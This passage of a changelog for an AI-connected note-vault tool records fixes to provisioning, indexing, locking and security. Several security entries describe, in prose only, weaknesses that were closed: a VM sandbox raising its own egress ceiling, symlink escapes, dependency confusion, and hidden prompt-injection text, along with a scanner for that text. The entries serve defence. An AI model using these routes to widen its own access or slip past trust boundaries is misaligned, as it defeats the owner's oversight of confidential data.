  item 8 previously applied "whether or not the overlay's own `voice/` file
  names its own list", which let a fixed list of AI-writing tells strip words an
  owner had deliberately chosen. The rest of §1 is structural craft (topic
  sentences, active voice, the "so what" test) and still applies
  unconditionally; a list of banned WORDS is vocabulary, and vocabulary is owner
  identity, so §1 now defers to `<vault>/overlay/voice/` for it. The kernel
  skill continues to carry zero owner identity; all owner signal comes from
  `<vault>/overlay/`, which is never indexed, committed, or published (ADR-0003
  Ruling e).

## [0.20.33] — 2026-08-31
### Added
- **One command wires a whole vault: `brain provision-local <vault> --workspace
  <dir> [--model-dir <model>]`.** It performs all six wires an operator
  previously ran by hand --- `brain init --full --apply`, workspace staging, the
  host registry row, the cowork-vm registry row, the `brain-mcp` Claude Desktop
  entry, and `<workspace>/deliverables` merged into the nightly job's
  `BRAIN_WORKSPACE_SWEEP_DIRS`. It is CONVERGENT, not short-circuited: a second
  run on a fully wired vault changes nothing and prints `already wired` per
  wire, and a run on a HALF-wired vault completes only what is missing. It
  exits non-zero naming the wire that failed, and runs every wire before
  reporting rather than stopping at the first. The drain path keeps its own
  `already-registered` short-circuit --- the drain is not a repair path.
- **`brain doctor` carries a non-gating `vault wiring` row per registered
  vault**, and `brain alerts` surfaces the count, so a half-wired vault is
  visible without running the provisioner to find out.
- **`config.nightly_plist_path(vault)`** --- one resolver for the nightly
  launchd plist, honouring `$BRAIN_LAUNCH_AGENTS_DIR`, used by the provisioner
  and the doctor alike so tests never touch the owner's real `LaunchAgents`.
- **A Cowork VM can update its own notes in place (UPD-01)**, through the same
  audited draft path; a refused draft now says so instead of failing silently.

### Security
- **The CLI leg's SEC-06 read record fails closed (VULN-3385, A-05).** A host
  read whose access record could not be written previously returned the notes
  anyway --- the broker leg dropped that swallow in 0.20.32, the CLI leg kept
  it, and the CLI is the leg the docs point every session at and the one the
  nightly job runs. The CLI streams to stdout and cannot un-print, so gated
  output is now HELD until the record is written, then released --- or
  discarded, with exit code **5** and a message naming the cause. Only output
  emitted after the classification gate has fired is held, so `maintain`,
  `rebuild` and `doctor` stream exactly as before. `BRAIN_READ_LOG=0` remains a
  deliberate opt-out and still answers normally.
- **Both broker egress leaks closed, and the full-vault ceiling stays
  (owner option A).** `get`/`read` return the absent-shaped egress report
  whenever nothing surfaced, so a clamped caller cannot tell a withheld id from
  a missing one; `vault_languages` now gates its note list, leaves a read
  record, and counts only admitted notes.
- **VULN-3385 is recorded as MITIGATED, not closed**, with the residuals stated
  plainly in `docs/security-acceptances.md` A-05 and
  `docs/security/vuln-3385-risk-reduction.md`.

### Fixed
- **`brain doctor`'s Cowork rows follow a vault that moved off the mount.**
  Three separate rows built their paths as `<vault>/.brain/...`, which is wrong
  once a vault is relocated off the Cowork mount, and each failed differently:
  the two staging rows reported a false `stale` and exited 1 on a correctly
  wired vault (the relocation-aware replacements existed in `vmstaging.py` but
  the facade still re-exported the old pair, so the fixed code was never run);
  the cp310/cp311 vendor ABI row simply VANISHED, because `is_dir()` was False
  and a missing row looks exactly like a healthy one. All three now resolve
  through `cowork_staging.staging_root`, the one relocation-aware resolver.
- **The Cowork leak scan cannot hang, and the publish guard asks the engine
  (CUT-03).**
- **A lane that loses its embedder can no longer poison the index.** On
  2026-08-26 the COS nightly ran under `/opt/homebrew/bin/python3`, which has
  no `onnxruntime`, so embedder auto-selection degraded to the non-semantic
  `HashEmbedder` and its rebuild stamped `hash-v1` over a `BAAI/bge-m3-int8`
  index. Semantic search ran on effectively random vectors for 36 minutes, and
  the next `maintain` correctly spent 9h45m rebuilding 2,959 notes to undo it.
  Three fixes, at three different depths:
  - `_SchemaMixin._create_schema` now REFUSES to build an index when the
    embedder is an implicit fallback, as its first statement — before its own
    `DROP TABLE`s, so the index it protects survives the refusal.
    `HashEmbedder` carries `implicit_fallback`, set only on the auto-degrade
    path; `BRAIN_EMBEDDER=hash` remains an unaffected explicit escape hatch.
  - The COS launchd job pins `COS_PYTHON` to the engine venv and sets
    `BRAIN_REQUIRE_REAL_EMBEDDER=1`, which the `maintain` lane already had.
    One interpreter for every host lane that writes the index.
  - A `sync` that escalates to a full rebuild now SAYS SO before it starts,
    naming the stored and live model and dim. The line is deliberately not
    gated on `progress_enabled()`: an escalation is a decision, not a progress
    tick, and the lane that needs it writes to a redirected log.
- **A long rebuild is no longer silent under launchd.** `progress_enabled()`
  requires a TTY, and launchd stderr is a log file, so the 9h45m run emitted
  nothing at all and three sessions read it as a hang. `scripts/brain-brief.sh`
  now sets `BRAIN_PROGRESS=1` on the `maintain` command alone — not in the
  plist, where every spawned subprocess would inherit it.
- **The writer lock no longer reports a holder that has exited.** The lockfile
  record is written on acquire and never cleared: release unlocks the fd
  without truncating, and a killed process never reaches release at all.
  `_read_holder` now probes the recorded pid with `os.kill(pid, 0)` (Unix
  only) and carries `alive`; `WriterLockBusy` says plainly when the named pid
  is gone. The best-effort caveat is kept on every branch — a running pid is
  still not proof that this pid holds this lock.
- **Tests no longer leave lockfiles on the developer's machine.**
  `host_lock_dir` resolves under `$BRAIN_INDEX_DIR` when set and the shared
  app-data base otherwise, and a writer lock is released by unlocking the fd,
  never by unlinking the file — so every test with a throwaway vault left one
  behind for good. Measured 2026-08-27: 88,062 files, 225 MB, oldest
  2026-08-01. The suite now REDIRECTS that one resolver to a session
  directory rather than pinning `$BRAIN_INDEX_DIR` globally; pinning was tried
  first and reverted, because it moves every test's index too and xdist
  workers then share host state (`run_doctor` returned `ok: False` off a
  sibling test's debris). Three details are load-bearing and each cost a gate
  run to find:
  - **Both bindings.** `config.py` re-exports `host_lock_dir` into its own
    namespace. Same object, two module attributes; patching one leaves the
    other on the real directory.
  - **The real resolver stays reachable** as `_real_host_lock_dir`, because
    `tests/test_cos_pathguard_locks.py` exists to verify that function's
    fallback and its resolution-only contract — a guard that hides what it
    guards turns those into tests of the stub.
  - **A monkeypatch does not cross a process boundary.** A spawned child
    inherits the environment, not a patched attribute, so
    `test_concurrency.py` and `test_cowork_restage.py` pin their children's
    `$BRAIN_INDEX_DIR` explicitly. Verified by measurement: 0 files added to
    the live locks directory across a full parallel suite.


## [0.20.31] — 2026-08-27
### Security
- **The audit public key is exportable, and the chain verifies against it**
  (VULN-3388). `brain audit-pubkey [--out FILE]` writes the verifying half of
  the signing key, and `brain verify-audit --pubkey FILE` checks the chain
  against a key supplied from outside. Until now the only thing that could
  verify the audit chain was the machine holding the private key, which makes
  "the chain is intact" an unauditable claim.
- **An unexplained classification downgrade no longer reaches the index or the
  VM snapshot** (VULN-3387). `sync` keeps the signed tier and reports
  `refused_downgrades`; snapshot publish withholds unexplained-drift notes from
  the VM copy and records `withheld_drift` on the manifest. The guard normalises
  chain-relative against index-absolute paths, because a bare rename otherwise
  makes a signed note read as unsigned. **Stated limit:** a full `brain rebuild`
  regenerates the index from the files and bypasses the sync refusal.
- **A VM session can no longer raise its own egress ceiling** (VULN-3386). The
  ceiling resolved from `$BRAIN_VM_MAX_EGRESS_TIER`, which the sandbox's own
  shell can export — the pentest's proof of concept did exactly that, and the
  unsigned mount file had the same hole, admitted in its own bootstrap comment.
  It now rides a HOST-SIGNED file verified against the pinned public-key anchor;
  a missing anchor, a missing file, a tampered value or a foreign vault id all
  fail CLOSED to the shipped `Internal` cap. **Behaviour change:** a vault that
  opted into a higher Cowork ceiling through the unsigned file must re-stage it
  once with `brain vm-egress-tier <TIER>`; until then its VM leg reads at
  `Internal`.
- **The corpus is scanned for concealed instructions** (SEC-05).
  `brain integrity --injection` finds instructions hidden where a reader cannot
  see them — bidirectional overrides, the Unicode TAG block, dense zero-width
  runs, hidden-styled spans, and instruction text broken up by invisible
  characters. Two signal classes, not one: converter noise (`U+200B`, `U+200E`
  sprinkled through ordinary prose by PDF and Word exports) and presenter-note
  comments are NOT concealment, and both are pinned as test negatives after the
  first version convicted dozens of entirely legitimate business documents.
  A document that merely QUOTES an attack stays indexable — a scanner that
  quarantines the security report is worse than no scanner.
- **A source hit now says it is untrusted content.** Every hit carrying a
  `zone` leaves the egress gate stamped `content_trust`: `raw/` is
  `untrusted-source`, `brain/` is `curated`. A model reading a source note
  previously had no signal that the text was DATA rather than instruction.
  Deliberately not the `provenance.trust` frontmatter key, which is the capture
  stamp for drafts.
- **Every read now leaves a record** (SEC-06). `verify-audit` covered writes and
  the query ledger covered only `search` and `dossier`, so a bulk sweep through
  `get`, `recent`, `grep` or `bases-query` left no trace at all. A host-private
  read log records the SHAPE of each access — verb, role, tier cap, how many
  notes crossed the gate, how many were withheld — and deliberately stores no
  query text, note ids, titles or paths. A log that has to be protected like the
  vault is a log nobody keeps. Host-only, on by default, `BRAIN_READ_LOG=0` to
  disable, and a failure to log never fails the read.
- **A deliverable admitted below the lane default is reported** (A-04). The
  `.classification` control file sits in the same drop tree the payload arrives
  in, so anything able to write the vault can plant one and hold a folder below
  `MNPI` — with every later drop signed by the host at that tier. Raise-only
  cannot fix it: `MNPI` is the top tier, so the file exists only to declassify,
  and refusing every lower value would delete the feature. The tier is honoured
  and every declassification now raises an `action_required` finding that
  reaches `brain alerts`, carrying counts and tiers only — never the project
  folder or filename, which are document titles.
- **The release runbook stopped documenting an install the code refuses.** Two
  sections told a human to resolve TestPyPI dependencies with
  `--extra-index-url`, which lets anyone registering one of this project's
  unconstrained dependency names win the resolution and execute on a machine
  holding publishing credentials. `_clean_venv_check` has refused that shape
  since 2026-08-07; the prose kept teaching it.
- **Release commits and tags are signed**, and the check runs before anything
  else in the pipeline.

### Fixed
- **`brain update` can finish from a clean-room export.** `git tag -l` ran in a
  form that treats a missing repository as a hard error, and an export omits
  `.git` deliberately — so the update stopped at `dist_rebuild`, before the
  Cowork workspace restage. The one install shape with no other way to update
  was the one that could not. A tree with no repository now has no baseline and
  falls back to the version on disk; any OTHER git failure still raises, because
  "no tags" and "git is broken" must not look the same to a guard whose job is
  refusing a version regression.
- **`bases-query` refuses an unknown filter key** instead of silently dropping
  it and returning a wider answer than was asked for.
- **`recent` applies the same retirement filter `search` does**, so a retired
  version no longer appears current in one surface and not the other.
- **A deliverable marker is retired by the payload it points at.**

### Changed
- **The build base image is re-pinned** to the 2026-08-26 `python:3.12-slim`
  digest. Verified rather than assumed: `perl-base` is still 5.40.1-6 in the new
  image, so the container scanner's outstanding rows persist and a no-fix filter
  on them is correct.
- **Shell scripts are linted** (shellcheck at error severity) — they were
  entirely unscanned — and the quality ratchet is green again.
- **`CONTRIBUTING.md` exists**, because a clean-room export model needs a stated
  way in.

## [0.20.30] — 2026-08-25
### Changed
- **PyPI publishing moved off the maintainer's machine and onto CI.** SLSA
  defines Build L0 as software built and run on the same machine, and PyPI
  accepts a PEP 740 attestation ONLY from a Trusted Publisher — so a local
  `twine` upload could never carry provenance at any level of care. The `v*`
  tag push now runs `.github/workflows/pypi-publish.yml`, which builds and
  uploads over OIDC with attestations on; the pipeline's own `pypi` phase is
  gone, and its artifact check (`verify_served_artifacts`, which compares the
  SERVED archive against our code member by member) is not.

### Security
- **An unattended update now requires an attestation from this project's own
  CI publisher** (A-03). The nightly installs as the owner with no human
  present, so a compromised index account runs install hooks with the vault,
  the index and the signing key in reach. `brain.attestation.verify_publisher`
  asks PyPI whether the version came from the same repository and workflow as
  every other release, fails CLOSED on any uncertainty, and holds the upgrade
  with an `update:attestation-held` banner. **`brain update` is deliberately
  not gated** — it runs the whole chain end to end whenever the owner directs
  it. Until a release publishes through CI, none carries an attestation and
  every unattended upgrade holds; that is the gate working.
- **A rendition no longer loses its classification.** Retargeting a format twin
  at `<slug>-<ext>` rebuilt the note metadata from a helper that declares
  `Internal`, discarding the ENF-04 tier verdict, its stamps and the
  deliverable lane's declared tier — so a rendition of an MNPI document was
  signed, corpus-admitted and anchored at `Internal`.
- **The mechanical-retry scan no longer follows links out of the quarantine
  tree.** `Path.is_file()` follows symlinks and that tree is writable from the
  Cowork VM, so a planted link offered the host any readable file as a retry
  target — and a retry re-ingests as a signed source. Symlinked reason
  directories are refused too.
- **OCR is bounded** (`$BRAIN_OCR_TIMEOUT_SECONDS`, default 120s). It ran
  unbounded inside the hourly fold, inside the single-writer lock, so one
  pathological image stalled every index-mutating verb on the host.
- **`search --explain` no longer names a withheld note.** The fan-out guard's
  demotion list carried raw pre-egress ids, and `pin.applied` plus
  `rerank_gate.reason` each disclosed on their own that a hidden note matched a
  guessed title. A withheld pin now collapses to the shape a query with no pin
  produces.
- **`brain write --untrusted-author`**, used by the synthesis sign-drain, so
  LLM-written notes pass the audited draft path's controls before signing.
- **The commit-time client-name gate looks inside identifiers.** A word
  character includes the underscore, so a whole-word pass read
  `CLIENTCODE_Project_Memo.docx` as one word and no denylisted term inside it
  could match — a filename, a slug or a generated symbol being exactly the
  shape a client name arrives in. Both the commit hook and the release scan now
  also match against a boundary-split copy, sharing ONE definition of a
  boundary. The hook also mirrors the export's suffix excludes, not just its
  prefixes, so it no longer fires on files the export cannot ship.
- The quarantine banner no longer lists filenames — a quarantined drop is an
  unclassified document whose title alone can carry a client name past the
  gate. The COS attachment fetch refuses a name collision instead of
  overwriting.

Accepted risks, with the ruling behind each: `docs/security-acceptances.md`.

### Fixed
- `brain update` no longer dies at the first workspace whose sync is slow. The
  re-stage borrowed the shared runner's 120s default — sized for `claude
  plugin` calls — while its `brain sync --publish` takes 3m41s over 2955 notes
  on the reference vault, so every update there raised an unhandled
  `TimeoutExpired` and left the SECOND vault at the old version, silently. The
  sync now gets `WORKSPACE_SYNC_TIMEOUT_S` (30 min) and a workspace that still
  exceeds it is reported as failed while the rest are staged.

## [0.20.29] — 2026-08-25
### Changed
- The drop zone INGESTS a second format of a document it already holds, under
  `<slug>-<ext>`, instead of refusing it as `note_id_collision`. The lane
  slugifies a filename STEM, so `memo_v15.pdf` and `memo_v15.md` claimed one
  id and the second was quarantined — reachable by nobody (measured: one such
  file on the reference vault, and every docx+pdf attachment pair would have
  joined it). RETIRING the rendition stays an owner decision through the
  version-link lane's format-twin proposal. A same-format collision still
  quarantines, and a taken `<slug>-<ext>` falls back to the collision.
- The query-capture append lock waits up to `APPEND_LOCK_WAIT_S` (0.25 s)
  instead of failing the moment it is busy: 1374 historical
  `append_lock_unavailable` failures with 0 consecutive were concurrent
  searches losing a race by microseconds, each a query missing from the
  ledger. Still bounded hard — a search never waits on observability.

### Fixed
- The VER-01 fold retires a rendition under the family's LIVE head, and only
  after the chain loop has run. `core.supersede` refuses a target that is
  itself retired, so a rendition of an already-superseded version (`…-v52-
  preview` when v52 is retired by v53) failed — measured on the first 0.20.28
  fold: 10 of 11 preview renders errored, 1 retired.

## [0.20.28] — 2026-08-25
### Changed
- `search` / `hybrid-search` / the MCP `search` verb HIDE versions a supersede
  chain retired (`is_latest_version: false`) by default; `--include-retired`
  (CLI) / `include_retired` (MCP) brings them back. Measured on the reference
  vault before the change: 522 of 2003 sources retired, 29% of top-10 slots
  going to old versions, a retired version at rank 1 on 5 of 15 queries.
  `search --explain` traces the dropped rowids as `retired_hidden`.
- The nightly VER-01 fold reads a RENDITION marker (`…-v52-preview`) and
  retires the rendition under its primary (`…-v52`) instead of leaving a second
  live copy per version; the version-link lane strips the same marker from
  its family stem.
- The version-link lane proposes FORMAT TWINS (owner ruling A, second
  part): two live notes with one name stem, different original formats
  (`.pdf` beside `.md`), no advancing version marker and near-duplicate
  content — a pair the "strictly newer date" rule could never order because
  both landed the same day. Oriented by `versionlink_stages.FORMAT_PREFERENCE` (the curated
  `.md` extraction stays, the `.pdf` retires under it), propose-only, one
  owner question per batch. Rules version `vl-3`.

## [0.20.27] — 2026-08-23
### Added
- **The attachment lane actually ingests.** A COS night now fetches the
  attachment bytes over the read lane's own envelope and hands them to the
  vault. Before this the lane had no producer at all: it asked a candidate's
  CATEGORY whether a file existed instead of asking whether a file existed, and
  a `both` lane demanded a file no lane could ever claim. Presence wins now —
  a candidate naming a real non-inline file claims it regardless of its
  category's lane.
- **`Brainiac · Ingested` — the mailbox says what the vault took.** A second
  axis, not a fifth priority chip, so it never competes with the priority
  ranking. The mark is planned from the ingestion MANIFEST rather than from the
  judge's verdict, so it records what the vault actually took, and the mutation
  lane may only ADD it, never remove it. It covers a thread ingested by its
  TEXT as well as by its attachments; it previously read attachments only, so
  it fired on nothing.

### Fixed
- **The run validator's mutation toolchain never rode the wheel.**
  `cos_runverify_io.tools_dir()` selects a directory by testing for two files
  and then loads a third, `cos_mutate.py`, which no release mirrored. On every
  installed engine the resolver picked the wheel's own `_assets/tools/`, the
  plan-binding control could not re-hash the frozen plan, and every mutating
  night scored INCONCLUSIVE — quarantining its own proposals instead of
  ingesting them. 28 files added to the mirror, guarded by a test that reads
  the real `_load_script` call sites out of the engine source and walks their
  import closure.
- **Two batches of the same files on one day minted one id.** The broker pins
  its clock to 03:00Z when the CLI hands it a date, so a content-only id
  repeated across enqueues, appending an `open` row for an id the ledger had
  already `consumed`. That row could never be answered and blocked every night
  at exit 18 until its expiry.
- **An attached email is not a file**, and one of them stopped a whole night.
- **An attended backfill with no ingest bridge is a paid night that ingests
  nothing.** It now refuses before the browser and before any model call.
- **A commit killed the night that was reading the script.** Bash reads a shell
  script incrementally, so committing `tools/cos_nightly.sh` mid-run shifts its
  byte offsets and kills it with a syntax error on a valid line. A pre-commit
  hook refuses that commit while a night runs.
- **A frozen fixture date rotted into a rule threshold.** The grounding canary's
  honest ACT row carried a hard-coded received stamp; `draft.stale_ask_form`
  refuses a standard-form ACT row older than 7 days, so the canary passed for
  exactly eight days and then failed forever. The row is fresh by construction
  now.
- **The anti-quote guard threw away the verdicts it was meant to protect**, and
  only ever hit the rows that named the right note.
- **The file lane's staging directory lived only in the other job's plist.**
- Exit code 20 (attachment lane short delivery) was written `##`, so it never
  lined up with its own table.
- A run-begin refusal surfaced as a bare `KeyError`.
- E4 joined on the drop file, which is the wrong record to prove the mark.
- A drawn row whose body-open was refused was filed as starved.

### Changed
- The 2026-08-14 chip ruling narrows to PRIORITY chips, so the ingestion mark
  is out of its scope by construction.

## [0.20.26] — 2026-08-22
### Added
- **`brain exceptions` — one command that reaches the page needing the owner,
  from every harness.** The nightly already wrote an exceptions page per
  vault; nothing but a bare filesystem path pointed at it, and a bare path is
  unopenable in two of the three harnesses. `--open` hands the page to the
  desktop, `--text` prints it where there is no browser (Codex, Cowork), and
  the bare form lists EVERY registered vault with its count and its path. It
  sweeps the same workspace registry `brain alerts` does, so the two surfaces
  cannot disagree about which vaults exist, and a vault whose nightly has not
  written a summary reports UNKNOWN with the reason — never `0`, which is the
  fabricated all-clear this repo has now shipped twice. **VM_ALLOWED**,
  pointed at the tier-gated mount copy. Not folded into `brain doctor`: that
  would be a third copy of a fact `alerts` already carries.
- **The exceptions page says what to DO, and now takes the decision itself.**
  It named findings in engine vocabulary — `extract_retry`,
  `invariant:unlinked_sources` — all accurate, none of it telling the owner
  anything. Every repair lane renders a sentence (pinned against
  remediation's own registry, so a lane added later cannot ship without one),
  every card with items states what to do about them, a shadow lane says it
  is watching and not fixing, and the withheld row keeps the tier word
  because that word is the REASON the row is blank. The healed section
  renders on the empty page too — "nothing needs you" is worth less than
  "nothing needs you, and here is what it repaired".

  Then the page became operable. Every waiting question is a radio group of
  its own options, every finding a checkbox, and a sticky bar turns the
  selection into ONE plain-English prompt copied to the clipboard, ready to
  paste into Claude Code, Codex or Cowork. Four things are deliberate: the
  prompt is plain English, not a script, because only the assistant on the
  other side knows which harness it is and what it may run; a WITHHELD
  question gets no picker at all, or its text would walk out through the
  clipboard; the two pages carry different references and so different
  closing instructions (the host page names `brain inbox --answer`, the mount
  page — whose ids are per-render display tokens — says to match by text);
  and each group opens on "Not now", since a radio cannot be un-picked and a
  mis-click must stay retractable. Nothing is fetched — style and script ship
  inside the page, which is opened from a file path, often with no network.
- **The owner questions had a page to be read on, and the unlabelled finding
  now names where its notes are.** `exceptions:unlabelled` told the owner to
  classify each note and named none: the producer computed the ids and threw
  them away. They are written to a host-private listing under the index dir,
  off the mount, and the finding names its PATH — where, never which. The
  listing is rewritten whole each run and deleted when nothing is unlabelled;
  a stale id is worse than no id.
- **Cost accounting for the nightly repair work.** Each model-backed branch
  reports `{tokens, cost_usd}` in its run outcome, the total joins the health
  history as `remediation_cost_usd` (sparse, last-non-null — an all-zero run
  records `None`, since a bare zero reads as unmeasured), and a regression
  raises `trend:remediation_cost` like any other finding. Three channels,
  because a trend cannot see a first occurrence.
- **An owner-class finding becomes a question the owner can answer**, and the
  nightly can now repair a defect it names rather than only naming it. A
  health finding with no declared owner meant nothing could act on it; a
  failure nobody retried was a finding forever.
- **`cos-run-begin --approve-cap=N`** — the attended archive gate answered
  from the session. The owner ruled on 2026-08-22 that approval moves into
  the assistant session; nothing implemented it, so the block printed `type
  GO` and did a bare `read`, reachable only from a TTY. What is approved is
  the BOUND, not the list: at most N archives, enforced in the planner and
  RE-CHECKED against the frozen plan before anything dispatches. Both halves
  are checked — run162's own plan recorded `archive_abort_cap: null` with 15
  archives in it. `--archive-cap=N` is untouched: the typed GO is still the
  only way in there, and the scheduled lane still skips the block entirely.

### Fixed
- **The desktop-ping kill switch spent the news instead of holding it.**
  `maybe_ping` recorded the new key-set hash BEFORE sending, so a ping
  suppressed by `BRAIN_NOTIFY=off`, or by running off macOS, was lost
  permanently — the next run read an unchanged set and never pinged again.
  The hash now advances only when there was nothing to send or the send was
  delivered. Separately, the suite-wide `BRAIN_NOTIFY=off` fixture had made
  every ping assertion vacuous; the guard is now a stub at the one
  `subprocess.run` site, so the path is genuinely exercised and no test can
  reach the owner's real Notification Center — which is what wrote 28 real
  banners in one day, measured 2026-08-21.
- **Default-deny was stated as a read rule and never as a write rule.** A
  missing or mis-cased `classification` normalizes to MNPI, which is right
  for READING and wrong anywhere a tier is CHOSEN. On an `("", "Internal")`
  pair the UNLABELLED note ranked highest, so accepting the cross-tier
  remediation raised the correctly-labelled Internal note to MNPI on the
  strength of a MISSING label — hiding it from every capped reader, the
  Cowork VM included — while the real defect reached nobody. A lane that
  picks a tier now REFUSES a default-denied one and reports the missing label
  as its own finding.
- **The COS read lane lost healthy nights to arming that had lapsed.**
  `prepare(ego)` arms the mail tab at the top of the night; the read scan runs
  6-7 minutes later, and OWA's user-agent brand gate can close again inside
  that gap. Two runs scanned a degraded page (`aria-setsize=0` on every row)
  and fetched no body at all. The read lane now re-arms before its scan, as
  the mutation lane already did. The first re-arm gate then died on the FIRST
  non-zero rc, which stopped run163 — a page that was fine, one second before
  a bare re-run came back armed; the retry is bounded at two and gated exactly
  as the first attempt, so a genuinely degraded page still stops the run, it
  just has to fail twice. A lapsed sign-in does not retry, because no retry
  can sign anyone in. The degraded state also got its own branch and its own
  words: it had been reported as a scanner that stopped short, which reads as
  a scrolling bug and cost a diagnosis pass hunting one.
- **One unopenable email was invalidating every COS run.** Two spellings of
  one concept: the driver banked any extraction above ZERO characters as a
  landed body open, while `cos_runverify` fails the run at or below 42 — the
  bare shell OWA drops a tab to when a conversation will not deep-link. So a
  REFUSED open was recorded as a landed one and the verifier failed the run
  over the row the driver had just certified. An INVALID run never permits
  claiming, so ONE unopenable email quarantined all 12 ingestion candidates
  on each of two nights. `body_open_succeeded()` is the one definition now,
  importing the verifier's constant rather than restating it.
- **A carriage return in an email body made a candidate unclaimable forever**
  — `read_text()` strips `\r`, so the content digest never matched again.
- **The Cowork VM reported a count it could not verify**, and could write the
  text a host session read as instructions. The VM leg now verifies the
  signed exceptions summary — signature, workspace identity, schema,
  freshness — against an identity anchor staged at install time, and reports
  `unreachable` rather than a fabricated zero.
- **A half-dead load was served to the next caller as a hit** (`runverify`),
  a backlog count alerted while the lane that clears it was unwatched, and a
  tier guard reported a candidate it could not READ as one it had CLEARED.
- **`cos-run-begin` had lost `--attended` in the CLI split**, so no attended
  run could start at all.
- **The context diet moved CLAUDE.md's import and left the guard on the old
  name.** `framework_sync.check_claude_md_import` feeds
  `maintenance_outcomes`, so the nightly reported the framework as drifted
  every run. The guard accepts either import on its own line now — it
  encodes the assumption (Claude Code loads the conventions at startup),
  not the filename of the day.

### Changed
- **CLAUDE.md is a ≤200-line core plus path-scoped rules.** It imported the
  whole 89.6 KB AGENTS.md on every call. `AGENTS.md` stays byte-for-byte
  canonical for Codex, Gemini and the Desktop Code tab; Claude Code reads
  `AGENTS-core.md` and loads the rest from `.claude/rules/*.md` only when a
  matching file is touched. Measured first-call tokens: 97336 → 73228.
  Content preservation verified by sorted-lines diff: nothing missing.
- **The session-start banner names a command, not a path** — `N thing(s) need
  you — run \`brain exceptions --open\`` — and it is ONE unified line over
  open owner questions, dead automation and untriaged findings.
- **`/brain-inbox` is gone from every string the owner can see.** Two
  survived the move to dialogue, one of them LIVE in `brain brief` and `brain
  status`. A source-level guard now scans every string in the package so the
  text cannot come back one call site at a time; comments and docstrings are
  exempt, since naming the command is not the same as sending the owner to
  run it.
- **Twenty-three end-to-end probes over the disposition paths**, each seeded
  from the real producer and asserting the RECORDED REASON rather than the
  outcome, and each ending in an `_inverse()` that re-runs the assertions
  with the mechanism broken. Three engine guards were deleted to prove the
  probes go red for real.
- **The vendored quality checkers are re-synced** and the five files a merge
  pushed over the limit are recorded, so the self-written bar is closed here
  too.

## [0.20.25] — 2026-08-20
### Fixed
- **`brain alerts` reported what had been ANNOUNCED, not what was true.** It
  read `.brain/notify-sent/*.marker` over a 48-hour window, and a marker is
  the desktop notification's once-a-day dedup: it records that a finding was
  surfaced on a day, never that it still holds. So a condition fixed at noon
  kept alerting until the day after tomorrow — measured on the reference vault
  2026-08-20, four reported keys with three of them corpus invariants already
  back at zero. `brain maintain` already computes the true set every run, so
  it now writes that set to `notify-sent/current.json`, rewritten from scratch
  each run, and the digest reads it. Recorded before the `BRAIN_NOTIFY` check:
  the digest is a separate channel from the ping, and silencing one must not
  blind the other. Silence still never means "could not look" — a feed older
  than two days reports the dead `maintain` instead of reciting its frozen
  findings, and a missing feed on a vault that HAS run `maintain` reports that
  the engine predates the feed.

### Added
- **`brain install-hook`** — places `~/.claude/hooks/brainiac-alerts.sh` and
  registers it as a `SessionStart` hook. `docs/harness-wiring.md` called that
  channel HARD ("the harness injects it") while no install path placed the
  script: it rode the wheel and nothing copied it, so every owner but the
  author got the soft AGENTS.md line, which a model can forget. The same leg
  now runs on every `brain update`, which is what repairs a host still
  carrying the pre-0.20.7 INLINE copy of the digest — the copy that reads
  markers. It only ever ADDS its own entry, never touching `permissions` or
  any other key, and a `settings.json` it cannot parse is refused rather than
  replaced. **On a harness-managed `~/.claude` it writes nothing but the
  script** (owner ruling 2026-08-20, "brainiac auto update should not update
  shit in gearbox"): a deploy target has exactly one writer, so the engine
  ships its own artifact and the harness declares the wiring. Detected by the
  deploy tooling a harness leaves behind (`scripts/gearbox`,
  `scripts/deploy.pathspec`); a standalone host registers itself as before,
  or `install-hook` would place a script nothing ever runs.
- **A `brain doctor` row for that hook, and it GATES.** A deleted or
  unregistered hook is silent: the session opens with no banner, which reads
  exactly like a healthy vault. Nothing else notices — `install-hook` and
  `brain update` re-place the file, but only when something runs them. A host
  with no `~/.claude` at all reports `unmanaged` instead, since a machine that
  does not run Claude Code has no hook surface to be broken.

## [0.20.24] — 2026-08-20
### Fixed
- **`brain dossier` named withheld notes in the same breath as withholding
  them.** `core.dossier` builds each decision's `tensions` from its UNGATED
  candidate pool, and both transports gate `decisions` and `sources`
  separately — so a decision that survived the gate still carried the id,
  date, type and identity of notes the same response reported as withheld.
  Note ids are date+slug derived from titles, so this disclosed the existence
  and subject of Confidential/Restricted/MNPI documents to a leg clamped at
  Internal. The re-gate lives in `egress.py` beside `apply_gate`, because
  `mcp_verbs.dispatch_dossier` has the identical shape and fixing only the CLI
  would have left the MCP transport leaking. One definition, two call sites,
  one test each — both proved to fail on the unfixed code.
- **The provision drain followed a VM-planted `vault` symlink.** The guard
  realpath'd the WORKSPACE while `vault = marker.parent.parent` stayed
  unresolved, and under PRV-10 the untrusted leg owns that component on the
  shared mount. The test proves the exploit rather than asserting it: on the
  unfixed code the drain returns `provisioned` after running init/sync against
  the attacker's directory, plus a launchd nightly, a registry entry and an
  MCP server pointing there. It now requires
  `realpath(vault) == realpath(workspace)/"vault"` and records
  `skipped-symlink-escape` otherwise.
- **Carried-forward drift dispositions were trusted.** Records copied from the
  pre-2026-08-07 VM-writable path were promoted to host-private authority with
  no integrity check, and a disposition matches on path + issue + observed
  hash — every one known to whoever edited the note. They are now stamped
  `unverified_migrated`, refused by `match_disposition`, and surfaced as
  `needs_reconfirmation_migrated_from_mount`. Quarantine rather than deletion:
  the legacy reader exists to prevent a false tamper alarm on upgrade, and
  that reason still holds. An existing test had ASSERTED the vulnerable
  behaviour and is flipped.
- **A wrongful retirement set a floor no healthy vault could ever match.**
  Every WAT-01 metric counts defects IN A CORPUS, so removing documents
  improves the score and the ratchet can be won by damage. It was: the
  reference vault read `unlinked_sources = 0` across 19 runs while ~120
  documents from the 433-file hand retirement were out of the vault, and every
  healthy run after their reinstatement reported a REGRESSION against a floor
  that only existed because the corpus was broken. A floor is now stored WITH
  the population it was recorded against, and a metric may not set one on a
  run whose population fell below that basis. The guard only ever declines to
  LOWER a floor — a declined floor is reported as `floors_declined`, never a
  number that quietly did not change.
- **The release-asset phase raced the robot it had just started.** (Landed
  after the `v0.20.23` tag, so it ships here rather than there — the entry was
  filed under 0.20.23 by mistake.) Now that the tag push fires
  `npm-publish.yml`, that workflow's `github-release` job creates the GitHub
  Release itself, and this phase's "does it already exist?" check is a
  snapshot taken before that. Losing the race now means uploading onto the
  robot's Release instead of failing a run whose PyPI, git and npm legs had
  all landed. Any OTHER create error still fails.
- **Untrusted mail text was passed to the engine as a bare positional.**
  `tools/cos_ground_brain.py` handed sender and subject straight to
  `brain search`/`get`/`dossier`, so a value beginning with "-" parsed as an
  option and that thread went uncovered for a reason unrelated to the vault.
